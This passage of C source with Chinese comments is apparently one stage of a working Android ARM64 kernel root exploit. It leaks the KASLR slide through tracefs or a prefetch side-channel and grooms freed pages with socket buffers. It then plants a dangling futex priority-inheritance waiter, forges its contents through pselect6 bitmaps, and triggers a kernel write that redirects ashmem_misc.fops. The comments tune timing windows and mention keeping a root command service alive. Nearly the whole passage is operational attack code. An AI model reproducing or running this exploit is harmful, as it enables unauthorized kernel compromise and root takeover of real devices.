      for (size_t off = 0; off < len; off += 4096) p[off] = 0;
      munmap(p, len);
    }
  }

  /* ---- 吸收 order-3 空闲页 ---- */
  order3_hold_begin(&msg);

  /* ---- 关 memfd_leak + drain → leak slab 页回 buddy ---- */
  close(memfd_leak);
  memfd_leak = -1;

  /* ---- 边 drain 边发 reclaim skb（关键）----
   * 经验：drain 第 6 次 close 才会把空的 leak slab 页还给 buddy；旧写法把剩余
   * 26 个 close 全跑完才发 skb，窗口内空闲 order-3 页可能被后台/后续分配抢走
   * （实测偶发：trigger 时 fake_lock 页是全 0  -> rt_mutex_adjust_prio_chain+0x28c
   *  读 lock->waiters.rb_leftmost(0)+0x38 崩溃）。
   * 现在每 close 一个 prepare memfd 就立刻发 2 个 payload skb（每次两个 32KB
   * order-3 页），页面一释放就当场被 skb 捕获；最后再补发 STAGE34_RECLAIM_WANT
   * （默认 16）个 skb。总计约 80 sends / 8 对 socket / 每对 10x64KB=640KB < SO_SNDBUF。 */
  int skb_sent = 0, tx = 0;
#define RECLAIM_ONE()                                                      \
  do {                                                                     \
    int _pair = tx % SKB_RECLAIM_PAIRS;                                    \
    tx++;                                                                  \
    if (sendmsg(reclaim_sv[_pair][0], &msg, MSG_DONTWAIT) > 0) skb_sent++; \
  } while (0)
  {
    int diag = 0;
    int di = 0;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i += mm_objs_per_slab) {
      if (prepare_ctx.memfds[i] >= 0) {
        close(prepare_ctx.memfds[i]); prepare_ctx.memfds[i] = -1;
        RECLAIM_ONE();
        RECLAIM_ONE();
        if (diag) {
          char tag[32];
          snprintf(tag, sizeof(tag), "drain#%d", di);
          log_mm_slabinfo(tag);
        }
        di++;
      }
    }
  }
  {
    int extra = (int)env_long("STAGE34_RECLAIM_WANT", 16);
    for (int i = 0; i < extra; i++) RECLAIM_ONE();
  }
#undef RECLAIM_ONE
  LOG("[*] reclaim sends=%d (interleaved; payload page %016zx)", skb_sent, (size_t)page_base);

  log_mm_slabinfo("after-reclaim-sends");
  order3_hold_end();
  kernelsnitch_cleanup(ks);

  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
    if (prepare_ctx.memfds[i] >= 0) { close(prepare_ctx.memfds[i]); prepare_ctx.memfds[i] = -1; }
  }
  return skb_sent > 0;
}

/* ===================== pselect6 栈伪造（4.14） ===================== */
static uint64_t g_ps_in_t[PSELECT_WORDS], g_ps_out_t[PSELECT_WORDS], g_ps_ex_t[PSELECT_WORDS];
static uint64_t g_ps_in_c[PSELECT_WORDS], g_ps_out_c[PSELECT_WORDS], g_ps_ex_c[PSELECT_WORDS];
static _Atomic uint32_t g_ps_seq;
static _Atomic uint64_t g_ps_t0;
static _Atomic int g_threads_start;
static uint64_t g_cntfrq;
static void wait_threads_start(void) {
  while (!atomic_load_explicit(&g_threads_start, memory_order_acquire)) {
    syscall(SYS_futex, (int *)&g_threads_start, FUTEX_WAIT_PRIVATE, 0, NULL, NULL, 0);
  }
}
static void release_threads_start(void) {
  atomic_store_explicit(&g_threads_start, 1, memory_order_release);
  syscall(SYS_futex, (int *)&g_threads_start, FUTEX_WAKE_PRIVATE, 0x7fffffff, NULL, NULL, 0);
}
static int g_nullfd = -1, g_efd = -1, g_epfd = -1;

static inline uint64_t rd_cntvct(void) {
  uint64_t v;
  __asm__ __volatile__("mrs %0, cntvct_el0" : "=r"(v));
  return v;
}

static void build_pselect_stamp(void) {
  memset(g_ps_in_t, 0, sizeof(g_ps_in_t));
  memset(g_ps_out_t, 0, sizeof(g_ps_out_t));
  memset(g_ps_ex_t, 0, sizeof(g_ps_ex_t));
  /* waiter+0x00 (tree.__rb_parent_color) = 写值；waiter+0x08 (rb_right) = 0 */
  g_ps_out_t[3] = (uint64_t)fake_fops;
  /* waiter+0x10 tree.rb_left = 写目标；+0x18..0x28 pi_tree=0；+0x30 task */
  g_ps_ex_t[0] = (uint64_t)binwrite_target;
  g_ps_ex_t[4] = (uint64_t)fake_task;
  /* in[0]、in[1] 用于“生成” res_in：waiter+0x38=lock, +0x40=prio|pad */
  g_ps_in_t[0] = (uint64_t)fake_lock;
  g_ps_in_t[1] = (uint64_t)STAMP_WAITER_PRIO;
  /* 好窗口延长桩：do_select 按 word0→word4 顺序扫描。
   * word0 处理完 → res_in[0]=waiter->lock 就位；word1 处理完 → prio 就位。
   * word2/3/4 的输入位图不落在 waiter 内（in[3]@-0x28, in[4]@-0x20,
   * out[2]@-0x08；res_in[3..4]/res_out[2] 也都在 waiter+0x50 之后），
   * 因此可以把这些位全置 1，并在对应 fd 128..319 上 dup2 一个 epoll fd：
   * 每个 epoll poll（mutex + ready list 扫描）约 130ns，192 个桩让
   * pselect 单次调用从 ~1.7us 拉长到 ~27us，bad（lock=0）窗口占比降到 ~3%。
   * 同时用 g_ps_seq/g_ps_t0 让主线程按相位在 word0 完成后才触发。 */
  g_ps_in_t[3] = ~0ULL;
  g_ps_in_t[4] = ~0ULL;
  g_ps_out_t[2] = ~0ULL;
}

/* 提前准备好慢 poll 桩（eventfd+epoll）与 /dev/null，并挪到 >=400：
 * 这些文件对象的分配放在页回收/释放之前，避免回收失败时空闲的 order-3 页被
 * kernel stack/task 等后续分配抢走。 */
static int prepare_stamp_aux(void) {
  g_nullfd = open("/dev/null", O_RDONLY | O_CLOEXEC);
  if (g_nullfd < 0) { LOG("[-] open /dev/null errno=%d", errno); return 0; }
  g_efd = eventfd(0, EFD_CLOEXEC | EFD_NONBLOCK);
  if (g_efd < 0) { LOG("[-] eventfd() errno=%d", errno); return 0; }
  uint64_t one = 1;
  if (write(g_efd, &one, 8) != 8) { LOG("[-] eventfd write errno=%d", errno); return 0; }
  g_epfd = epoll_create1(EPOLL_CLOEXEC);
  if (g_epfd < 0) { LOG("[-] epoll_create1() errno=%d", errno); return 0; }
  struct epoll_event ev;
  memset(&ev, 0, sizeof(ev));
  ev.events = EPOLLIN;
  ev.data.u64 = 0x50726f6265ULL;
  if (epoll_ctl(g_epfd, EPOLL_CTL_ADD, g_efd, &ev) != 0) {
    LOG("[-] epoll_ctl(ADD eventfd) errno=%d", errno);
    return 0;
  }
  if (g_nullfd < 400) {
    int nfd = fcntl(g_nullfd, F_DUPFD_CLOEXEC, 400);
    if (nfd >= 0) { close(g_nullfd); g_nullfd = nfd; }
  }
  if (g_epfd < 400) {
    int nfd = fcntl(g_epfd, F_DUPFD_CLOEXEC, 400);
    if (nfd >= 0) { close(g_epfd); g_epfd = nfd; }
  }
  if (g_efd < 400) {
    int nfd = fcntl(g_efd, F_DUPFD_CLOEXEC, 400);
    if (nfd >= 0) { close(g_efd); g_efd = nfd; }
  }
  LOG("[*] stamp aux ready: nullfd=%d epfd=%d efd=%d", g_nullfd, g_epfd, g_efd);
  return 1;
}

/* 把 payload 位图里置 1 的 fd 号全部铺好：
 *   - fd 0..127（word0/1）：dup2 /dev/null（poll=NULL → DEFAULT_POLLMASK，快，压缩 bad 窗口）
 *   - fd 128..319（word2/3/4 的延时桩）：dup2 一个已就绪的 epoll fd（poll 慢，拉长好窗口）
 * 同时把还要用的 fd（log、回收 socket、epoll/eventfd/null）挪到 ≥400 防止被 dup2 覆盖。 */
static int prepare_stamp_fds(void) {
  int need[PSELECT_NFDS];
  memset(need, 0, sizeof(need));
  uint64_t *sets[3] = { g_ps_in_t, g_ps_out_t, g_ps_ex_t };
  for (int si = 0; si < 3; si++) {
    for (int w = 0; w < PSELECT_WORDS; w++) {
      uint64_t word = sets[si][w];
      for (int b = 0; b < 64; b++)
        if ((word >> b) & 1ULL) need[w * 64 + b] = 1;
    }
  }

  /* 先挪走 log fd */
  if (g_logfd >= 0 && g_logfd < 400) {
    int nfd = fcntl(g_logfd, F_DUPFD_CLOEXEC, 400);
    if (nfd >= 0) { close(g_logfd); g_logfd = nfd; }
  }
  /* 再挪走回收 socket（后面还要用） */
  for (int p = 0; p < SKB_RECLAIM_PAIRS; p++) {
    for (int i = 0; i < 2; i++) {
      int fd = reclaim_sv[p][i];
      if (fd >= 0 && fd < 400) {
        int nfd = fcntl(fd, F_DUPFD_CLOEXEC, 400);
        if (nfd >= 0) { close(fd); reclaim_sv[p][i] = nfd; }
      }
    }
  }

  if (g_nullfd < 400 || g_epfd < 400) {
    LOG("[-] prepare_stamp_aux not ready (null=%d ep=%d)", g_nullfd, g_epfd);
    return 0;
  }

  int cnt_fast = 0, cnt_slow = 0;
  for (int fd = 0; fd < PSELECT_NFDS; fd++) {
    if (!need[fd]) continue;
    int src = (fd >= 128) ? g_epfd : g_nullfd;
    if (dup2(src, fd) != fd) {
      LOG("[-] dup2(src=%d -> %d) failed errno=%d", src, fd, errno);
      return 0;
    }
    if (fd >= 128) cnt_slow++; else cnt_fast++;
  }
  LOG("[*] stamp fds ready: fast=/dev/null %d fds, slow=epoll %d fds (nullfd=%d epfd=%d efd=%d)",
      cnt_fast, cnt_slow, g_nullfd, g_epfd, g_efd);
  return 1;
}

/* ===================== futex PI 悬空 waiter + 触发 ===================== */
static uint32_t f_wait, f_pi_target, f_pi_chain, f_clean;
static _Atomic int g_waiter_tid, g_waiter_ready, g_waiter_waiting, g_owner_started;
static _Atomic int g_owner_release_req, g_owner_released;
static _Atomic int g_stamp_ready, g_scheduled, g_stamp_failed, g_clean_done;
static _Atomic int g_stop_stamp, g_stamp_done;
static _Atomic int g_clean_start, g_clean_ready, g_clean_entered;
static _Atomic int g_wrpi_ret, g_wrpi_errno, g_stamp_loops;
static _Atomic int g_ps_ret, g_ps_errno, g_ps_ok;
static _Atomic long long g_ps_in0, g_ps_in1;
static pthread_t g_clean_thread;

struct local_sched_attr {
  uint32_t size;
  uint32_t sched_policy;
  uint64_t sched_flags;
  int32_t sched_nice;
  uint32_t sched_priority;
  uint64_t sched_runtime;
  uint64_t sched_deadline;
  uint64_t sched_period;
};

static long futex_call(uint32_t *uaddr, int op, uint32_t val, void *timeout,
                       uint32_t *uaddr2, uint32_t val3) {
  return syscall(SYS_futex, uaddr, op, val, timeout, uaddr2, val3);
}

static void *clean_holder(void *arg) {
  (void)arg;
  pin_to_core(4);
  wait_threads_start();
  while (!atomic_load(&g_clean_start)) usleep(500);
  futex_call(&f_clean, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  atomic_store(&g_clean_ready, 1);
  while (!atomic_load(&g_clean_entered)) usleep(250);
  usleep(20000);
  futex_call(&f_clean, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  return NULL;
}

static void pi_cleanup_self(void) {
  atomic_store(&g_clean_start, 1);
  while (!atomic_load(&g_clean_ready)) usleep(1000);
  atomic_store(&g_clean_entered, 1);
  futex_call(&f_clean, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  futex_call(&f_clean, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  pthread_join(g_clean_thread, NULL);
  LOG("[*] pi_cleanup_self done (dangling pi_blocked_on nulled)");
}

static long pselect_call(void) {
  memcpy(g_ps_in_c, g_ps_in_t, sizeof(g_ps_in_t));
  memcpy(g_ps_out_c, g_ps_out_t, sizeof(g_ps_out_t));
  memcpy(g_ps_ex_c, g_ps_ex_t, sizeof(g_ps_ex_t));
  /* 相位标记：在真正进入 syscall 前发布 seq + 时间戳，主线程据此在
   * do_select 好窗口内触发 sched_setattr（避开 zero_fd_set 到 word0 写完的空档）。 */
  uint32_t seq = atomic_load_explicit(&g_ps_seq, memory_order_relaxed) + 1;
  atomic_store_explicit(&g_ps_t0, rd_cntvct(), memory_order_relaxed);
  atomic_store_explicit(&g_ps_seq, seq, memory_order_release);
  return syscall(SYS_pselect6, PSELECT_NFDS, g_ps_in_c, g_ps_out_c, g_ps_ex_c, NULL, NULL);
}

static void *waiter_thread(void *arg) {
  (void)arg;
  pin_to_core(2);
  int tid = (int)syscall(SYS_gettid);
  atomic_store(&g_waiter_tid, tid);

  if (pthread_create(&g_clean_thread, NULL, clean_holder, NULL) != 0) {
    LOG("[-] waiter: pthread_create(clean_holder) failed errno=%d", errno);
    atomic_store(&g_stamp_failed, 1);
    return NULL;
  }
  wait_threads_start();

  long r = futex_call(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  if (r != 0) {
    LOG("[-] waiter: LOCK_PI(chain) ret=%ld errno=%d", r, errno);
    atomic_store(&g_stamp_failed, 1);
    return NULL;
  }
  atomic_store(&g_waiter_ready, 1);
  while (!atomic_load(&g_owner_started)) usleep(500);

  struct timespec now;
  clock_gettime(CLOCK_MONOTONIC, &now);
  struct timespec timeout = {now.tv_sec + 20, now.tv_nsec};
  atomic_store(&g_waiter_waiting, 1);
  errno = 0;
  long wr = futex_call(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout, &f_pi_target, 0);
  int we = errno;
  atomic_store(&g_wrpi_ret, (int)wr);
  atomic_store(&g_wrpi_errno, we);

  /* pselect6 栈伪造：一次让整个 waiter(0x50) 全被写好 */
  errno = 0;
  long pr = pselect_call();
  int pe = errno;
  atomic_store(&g_ps_ret, (int)pr);
  atomic_store(&g_ps_errno, pe);
  atomic_store(&g_ps_in0, (long long)g_ps_in_c[0]);
  atomic_store(&g_ps_in1, (long long)g_ps_in_c[1]);
  int ok = (pr >= 0) && (g_ps_in_c[0] == g_ps_in_t[0]) &&
           (g_ps_in_c[1] == g_ps_in_t[1]) && (g_ps_in_c[2] == 0);
  atomic_store(&g_ps_ok, ok);
  atomic_store(&g_stamp_ready, 1);

  /* 两种模式：
   *  - 默认(loop)：一直 pselect 循环重写整段 waiter 栈（抗中断覆盖），
   *    风险：pselect 内部 zero_fd_set..do_select 重算 res_in 之间 waiter->lock=0。
   *  - STAGE34_SPIN_MODE=1：最后一次 pselect 后纯用户态自旋（无 syscall），
   *    但内核栈期间可能被中断帧覆盖。 */
  int loops = 0;
  if (getenv("STAGE34_SPIN_MODE")) {
    while (!atomic_load(&g_stop_stamp) && !atomic_load(&g_scheduled)) {
      pselect_call();
      loops++;
    }
    atomic_store(&g_stamp_loops, loops);
    if (!atomic_load(&g_scheduled)) {
      pselect_call();
      atomic_store(&g_stamp_done, 1);
      while (!atomic_load(&g_scheduled)) {
        __asm__ __volatile__("yield" ::: "memory");
      }
    }
  } else {
    while (!atomic_load(&g_scheduled)) {
      pselect_call();
      loops++;
    }
    atomic_store(&g_stamp_loops, loops);
  }

  futex_call(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  pi_cleanup_self();
  atomic_store(&g_clean_done, 1);
  for (;;) sleep(600);
  return NULL;
}

static void *owner_thread(void *arg) {
  (void)arg;
  pin_to_core(1);
  wait_threads_start();
  long r = futex_call(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  if (r != 0) {
    LOG("[-] owner: LOCK_PI(target) ret=%ld errno=%d", r, errno);
    return NULL;
  }
  while (!atomic_load(&g_waiter_ready)) usleep(500);
  atomic_store(&g_owner_started, 1);
  for (;;) {
    struct timespec ots;
    /* FUTEX_LOCK_PI 的 timeout 是 CLOCK_REALTIME 绝对时间 */
    clock_gettime(CLOCK_REALTIME, &ots);
    ots.tv_nsec += 300L * 1000 * 1000;
    if (ots.tv_nsec >= 1000000000L) { ots.tv_sec++; ots.tv_nsec -= 1000000000L; }
    errno = 0;
    long rr = futex_call(&f_pi_chain, FUTEX_LOCK_PI, 0, &ots, NULL, 0);
    if (rr == 0) break;
    if (atomic_load(&g_owner_release_req)) break;
  }
  long ur = futex_call(&f_pi_target, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  LOG("[*] owner: UNLOCK_PI(target) ret=%ld errno=%d", ur, errno);
  atomic_store(&g_owner_released, 1);
  for (;;) sleep(600);
  return NULL;
}

/* ===================== oracle：收包读回 payload 页 ===================== */
static int oracle_check(void) {
  int hit = 0;
  size_t cap = SKB_SEND_SIZE * 8;
  unsigned char *buf = malloc(cap);
  if (!buf) return 0;
  for (int p = 0; p < SKB_RECLAIM_PAIRS; p++) {
    size_t total = 0;
    for (;;) {
      if (total >= cap) break;
      ssize_t n = recv(reclaim_sv[p][1], buf + total, cap - total, MSG_DONTWAIT);
      if (n <= 0) break;
      total += (size_t)n;
    }
    if (total == 0) continue;
    size_t nmsg = total / SKB_SEND_SIZE;
    LOG("[*] oracle: pair %d recv %zu bytes (%zu msgs)", p, total, nmsg);
    for (size_t m = 0; m < nmsg; m++) {
      const unsigned char *mb = buf + m * SKB_SEND_SIZE;
      uint64_t v_scratch, v_r, v_l, v_w0r, v_w0pc, v_usage, v_lkowner, v_lk0;
      memcpy(&v_scratch, mb + SCRATCH_OFF, 8);
      memcpy(&v_r, mb + FOPS_OFF + 0x08, 8);
      memcpy(&v_l, mb + FOPS_OFF + 0x10, 8);
      memcpy(&v_w0r, mb + W0_OFF + 0x08, 8);
      memcpy(&v_w0pc, mb + W0_OFF + 0x00, 8);
      memcpy(&v_usage, mb + FAKE_TASK_OFF + TS_USAGE_OFF, 8);
      memcpy(&v_lkowner, mb + LOCK_OFF + RTM_OWNER, 8);
      memcpy(&v_lk0, mb + LOCK_OFF, 8);
      if (m == 0)
        LOG("[*] oracle: pair %d msg0 scratch=%016llx fops+8=%016llx fops+0x10=%016llx w0.right=%016llx usage=%016llx lkowner=%016llx lk0=%016llx",
            p, (unsigned long long)v_scratch, (unsigned long long)v_r, (unsigned long long)v_l,
            (unsigned long long)v_w0r, (unsigned long long)v_usage,
            (unsigned long long)v_lkowner, (unsigned long long)v_lk0);
      if (v_scratch == (uint64_t)fake_fops || v_r == (uint64_t)binwrite_target) {
        LOG("[+] ORACLE HIT pair=%d msg=%zu scratch=%016llx fops+8=%016llx fops+0x10=%016llx",
            p, m, (unsigned long long)v_scratch, (unsigned long long)v_r,
            (unsigned long long)v_l);
        hit = 1;
      }
    }
  }
  free(buf);
  return hit;
}

/* 相位锁定：等 waiter 线程下一次进入 pselect6，并在 syscall 入口后
 * [min_us, max_us] 之间返回（此时 do_select 已写完 waiter->lock/prio）。
 * 超时返回 0（调用方应放弃触发，避免在 bad 空档盲打导致 panic）。 */
static int wait_for_good_phase(uint32_t *last_seq, uint64_t min_us,
                               uint64_t max_us, int timeout_ms) {
  uint64_t frq = g_cntfrq ? g_cntfrq : 1920000ULL;
  uint64_t min_ticks = (min_us * frq) / 1000000ULL;
  uint64_t max_ticks = (max_us * frq) / 1000000ULL;
  uint64_t max_gap = (frq * 3) / 1000000ULL; /* 3us：主线程被抢占/调度的判定阈值 */
  if (max_gap < 2) max_gap = 2;
  uint64_t start = rd_cntvct();
  uint64_t timeout_ticks = ((uint64_t)timeout_ms * frq) / 1000ULL;
  uint64_t last_poll = start;
  for (;;) {
    uint64_t now = rd_cntvct();
    uint32_t st = atomic_load_explicit(&g_ps_seq, memory_order_acquire);
    if (st != *last_seq) {
      uint64_t gap = now - last_poll;
      *last_seq = st;
      last_poll = now;
      if (gap <= max_gap) {
        /* 主线程连续轮询中看到的 seq 跳变 → 时间基准用主线程自己的 cntvct，
         * 不依赖跨核计数器是否完全一致；等待 min_ticks 后立即触发。 */
        uint64_t t_start = now;
        uint64_t el = 0;
        do {
          __asm__ __volatile__("yield" ::: "memory");
          el = rd_cntvct() - t_start;
        } while (el < min_ticks);
        if (el <= max_ticks) return 1;
      }
      /* 若是主线程被抢占后才看到的陈旧跳变，丢弃并等下一次 seq。 */
    } else {
      last_poll = now;
    }
    if (now - start > timeout_ticks) return 0;
    __asm__ __volatile__("yield" ::: "memory");
  }
}

/* ===================== 同 boot 中毒守卫（基于 boot_id 的持久状态标记） =====================
 * 若某次尝试把 ashmem_misc.fops 写成 payload 页地址、但未能确认还原（或退出前状态不明），
 * 本 boot 后续再打开 /dev/ashmem 会拿到悬空/错误 f_op，同 boot 重试极易崩溃。
 * 记录当前 boot_id 到日志同目录的标记文件；同一 boot 内再次运行直接拒绝，重启后标记自然失效。 */
static void noh_poison_path(char *out, size_t cap, const char *logpath) {
  const char *slash = logpath ? strrchr(logpath, '/') : NULL;
  if (slash) {
    size_t dlen = (size_t)(slash - logpath);
    if (dlen > cap - 48) dlen = cap - 48;
    memcpy(out, logpath, dlen);
    out[dlen] = 0;
    snprintf(out + dlen, cap - dlen, "/.noh_ashmem_fops_poison");
  } else {
    snprintf(out, cap, "/data/local/tmp/.noh_ashmem_fops_poison");
  }
}

static int noh_read_boot_id(char *out, size_t cap) {
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (fd < 0) return 0;
  ssize_t n = read(fd, out, cap - 1);
  close(fd);
  if (n <= 0) return 0;
  out[n] = 0;
  while (n > 0 && (out[n - 1] == '\n' || out[n - 1] == '\r' || out[n - 1] == ' ')) out[--n] = 0;
  return n > 0;
}

static int noh_poison_same_boot(const char *ppath) {
  char cur[64] = {0}, saved[64] = {0};
  if (!noh_read_boot_id(cur, sizeof(cur))) return 0;
  int fd = open(ppath, O_RDONLY | O_CLOEXEC);
  if (fd < 0) return 0;
  ssize_t n = read(fd, saved, sizeof(saved) - 1);
  close(fd);
  if (n <= 0) return 0;
  saved[n] = 0;
  size_t l = strlen(saved);
  while (l > 0 && (saved[l - 1] == '\n' || saved[l - 1] == '\r' || saved[l - 1] == ' ')) saved[--l] = 0;
  return strcmp(cur, saved) == 0;
}

static void noh_poison_mark(const char *ppath) {
  char cur[64] = {0};
  if (!noh_read_boot_id(cur, sizeof(cur))) return;
  int fd = open(ppath, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0666);
  if (fd < 0) return;
  ssize_t w = write(fd, cur, strlen(cur));
  (void)w;
  close(fd);
}

/* ===================== main ===================== */
int main(int argc, char **argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  setvbuf(stderr, NULL, _IONBF, 0);
  __asm__ __volatile__("mrs %0, cntfrq_el0" : "=r"(g_cntfrq));
  if (!g_cntfrq) g_cntfrq = 1920000ULL;
  const char *logpath = "/data/local/tmp/stage34.log";
  if (argc > 1 && argv[1] && argv[1][0]) logpath = argv[1];

  g_t0_ms = now_ms();
  g_logfd = open(logpath, O_WRONLY | O_CREAT | O_TRUNC | O_APPEND | O_CLOEXEC, 0644);
  LOG("==== stage5 start ==== uid=%d pid=%d log=%s", getuid(), getpid(), logpath);
  char g_poison_path[256];
  noh_poison_path(g_poison_path, sizeof(g_poison_path), logpath);
  if (noh_poison_same_boot(g_poison_path)) {
    LOG("[!] POISON_SAME_BOOT: 本次开机上一次尝试遗留了不确定的 ashmem_misc.fops 状态；同一 boot 内不再重试，请重启手机后再试");
    LOG("[!] POISON_SAME_BOOT: previous attempt left ashmem_misc.fops uncertain in THIS boot; reboot before retrying (marker=%s)", g_poison_path);
    LOG("[-] stage5 FAIL");
    LOG("==== stage5 end ====");
    if (g_logfd >= 0) close(g_logfd);
    return 12;
  }
  /* App 模式：从 zygote/App 进程组脱离（setsid）。这样即使之后为激活 Zygisk Next/
   * LSPosed 重启 zygote、或 App 被系统回收，本进程与 root 命令服务（子进程）也不会
   * 被 zygote 进程组连带杀死（进程组被杀会释放 payload 页 → panic/重启）。
   * script 8 已用 `setsid ./stage5` 启动，这里再调用失败(EPERM)也无害。 */
  if (setsid() < 0) { /* already session leader or EPERM: harmless */ }

  struct rlimit rl;
  if (getrlimit(RLIMIT_NOFILE, &rl) == 0) {
    rl.rlim_cur = rl.rlim_max;
    setrlimit(RLIMIT_NOFILE, &rl);
  }
  if (getrlimit(RLIMIT_NPROC, &rl) == 0) {
    rl.rlim_cur = rl.rlim_max;
    setrlimit(RLIMIT_NPROC, &rl);
  }

  skb_buf = malloc(SKB_SEND_SIZE);
  if (!skb_buf) { LOG("[-] malloc skb_buf failed"); return 1; }

  if (!leak_slide(&g_slide)) {
    LOG("[-] tracefs slide leak failed (errno=%d), trying prefetch side-channel...", errno);
    if (!leak_slide_prefetch(&g_slide)) { LOG("[-] KASLR slide leak failed (both tracefs and prefetch)"); return 2; }
    LOG("[+] KASLR slide leaked via prefetch side-channel");
  }
  g_text = SLIDE_LINK_BASE + g_slide;
  LOG("[+] KASLR slide=%llx image_text=%llx ashmem_misc.fops=%llx",
      (unsigned long long)g_slide, (unsigned long long)g_text, (unsigned long long)(g_text + OFF_ASHMEM_MISC_FOPS));
  if (!prepare_stamp_aux()) {
    LOG("[-] prepare_stamp_aux failed");
    return 3;
  }
  f_wait = 0; f_pi_target = 0; f_pi_chain = 0; f_clean = 0;
  /* 线程与它们的 kernel stack / task_struct / 用户栈映射都在释放 order-3 页之前
   * 创建好（等 g_threads_start 才真正跑 futex 流程），避免 payload 页回收后
   * 被 thread stack 等后续分配抢走/清零。 */
  pthread_t owner_t, waiter_t;
  if (pthread_create(&owner_t, NULL, owner_thread, NULL) != 0 ||
      pthread_create(&waiter_t, NULL, waiter_thread, NULL) != 0) {
    LOG("[-] pthread_create failed errno=%d", errno);
    return 4;
  }

  if (!prepare_kernel_page()) {
    LOG("[-] prepare_kernel_page failed");
    return 2;
  }

  build_pselect_stamp();
  if (getenv("STAGE34_LOCK_PROBE")) {
    g_ps_in_t[0] = 0x1000ULL;   /* 故意非法：链一旦进入必崩 */
    LOG("[!] LOCK_PROBE: waiter->lock forced to 0x1000");
  }
  if (!prepare_stamp_fds()) {
    LOG("[-] prepare_stamp_fds failed");
    return 3;
  }
  release_threads_start();

  for (int i = 0; i < 5000 && (!atomic_load(&g_waiter_waiting) || !atomic_load(&g_owner_started)); i++)
    usleep(1000);
  if (!atomic_load(&g_waiter_waiting) || !atomic_load(&g_owner_started)) {
    LOG("[-] waiter/owner did not arm (waiting=%d started=%d)",
        atomic_load(&g_waiter_waiting), atomic_load(&g_owner_started));
    return 5;
  }
  usleep(200000);
  LOG("[*] pre-requeue: wait=%08x target=%08x chain=%08x", f_wait, f_pi_target, f_pi_chain);

  errno = 0;
  long r1 = syscall(SYS_futex, &f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)(uintptr_t)1, &f_pi_target, 0);
  LOG("[*] first CMP_REQUEUE_PI ret=%ld errno=%d (期望 -1/35 EDEADLK)", r1, errno);

  atomic_store(&g_owner_release_req, 1);
  for (int i = 0; i < 4000 && !atomic_load(&g_owner_released); i++) usleep(1000);
  LOG("[*] owner_released=%d", atomic_load(&g_owner_released));
  usleep(50000);

  uint32_t cmp = *(volatile uint32_t *)&f_wait;
  errno = 0;
  long r2 = syscall(SYS_futex, &f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)(uintptr_t)1, &f_pi_target, cmp);
  LOG("[*] second CMP_REQUEUE_PI cmp=%u ret=%ld errno=%d (期望 1)", cmp, r2, errno);

  for (int i = 0; i < 3000 && !atomic_load(&g_stamp_ready) && !atomic_load(&g_stamp_failed); i++)
    usleep(1000);
  LOG("[*] WRPI ret=%d errno=%d stamp_ready=%d failed=%d waiter_tid=%d",
      atomic_load(&g_wrpi_ret), atomic_load(&g_wrpi_errno), atomic_load(&g_stamp_ready),
      atomic_load(&g_stamp_failed), atomic_load(&g_waiter_tid));
  LOG("[*] pselect ret=%d errno=%d res_in=[%016llx %016llx ...] expect=[%016llx %016llx] ok=%d",
      atomic_load(&g_ps_ret), atomic_load(&g_ps_errno),
      (unsigned long long)atomic_load(&g_ps_in0), (unsigned long long)atomic_load(&g_ps_in1),
      (unsigned long long)g_ps_in_t[0], (unsigned long long)g_ps_in_t[1], atomic_load(&g_ps_ok));

  {
    struct local_sched_attr ga;
    memset(&ga, 0, sizeof(ga));
    errno = 0;
    long gr = syscall(SYS_sched_getattr, atomic_load(&g_waiter_tid), &ga, sizeof(ga), 0);
    LOG("[*] getattr(before): ret=%ld errno=%d policy=%u nice=%d prio=%u",
        gr, errno, ga.sched_policy, ga.sched_nice, ga.sched_priority);
  }

  int no_trigger = getenv("STAGE34_NO_TRIGGER") != NULL;
  int do_trig = atomic_load(&g_stamp_ready) && atomic_load(&g_ps_ok) && !no_trigger;
  int spin_mode = getenv("STAGE34_SPIN_MODE") != NULL;
  const char *de = getenv("STAGE34_TRIG_DELAY_US");
  uint64_t min_us = de ? (uint64_t)strtoull(de, NULL, 0) : 2;
  uint64_t max_us = min_us + 10;
  if (max_us > 12) max_us = 12;
  struct local_sched_attr attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  attr.sched_policy = 0;
  attr.sched_nice = 1;
  int phase_got = 0;
  uint32_t last_seq = 0;
  if (do_trig) {
    if (spin_mode) {
      atomic_store(&g_stop_stamp, 1);
      while (!atomic_load(&g_stamp_done)) {
        __asm__ __volatile__("yield" ::: "memory");
      }
    } else {
      last_seq = atomic_load_explicit(&g_ps_seq, memory_order_acquire);
      phase_got = wait_for_good_phase(&last_seq, min_us, max_us, 2000);
      if (!phase_got) do_trig = 0;
    }
  }
  /* 关键：wait_for_good_phase 返回后立刻进 syscall，中间不能有 LOG/文件写等
   * 额外 syscall（否则会错过好窗口 / 被调度走，出现干净未命中或崩溃）。 */
  long sr = -999; int serr = 0; uint32_t tid_target = 0;
  if (do_trig) {
    tid_target = (uint32_t)atomic_load_explicit(&g_waiter_tid, memory_order_relaxed);
    errno = 0;
    sr = syscall(__NR_sched_setattr, tid_target, &attr, 0);
    serr = errno;
  }
  if (do_trig) {
    LOG("[*] phase lock: got=%d seq=%u window=[%llu,%llu]us cntfrq=%llu spin=%d",
        phase_got, last_seq, (unsigned long long)min_us,
        (unsigned long long)max_us, (unsigned long long)g_cntfrq, spin_mode);
    LOG("[*] sched_setattr(nice 0->1) ret=%ld errno=%d", sr, serr);
    {
      struct local_sched_attr ga;
      memset(&ga, 0, sizeof(ga));
      errno = 0;
      long gr = syscall(SYS_sched_getattr, atomic_load(&g_waiter_tid), &ga, sizeof(ga), 0);
      LOG("[*] getattr(after): ret=%ld errno=%d policy=%u nice=%d",
          gr, errno, ga.sched_policy, ga.sched_nice);
    }
  } else {
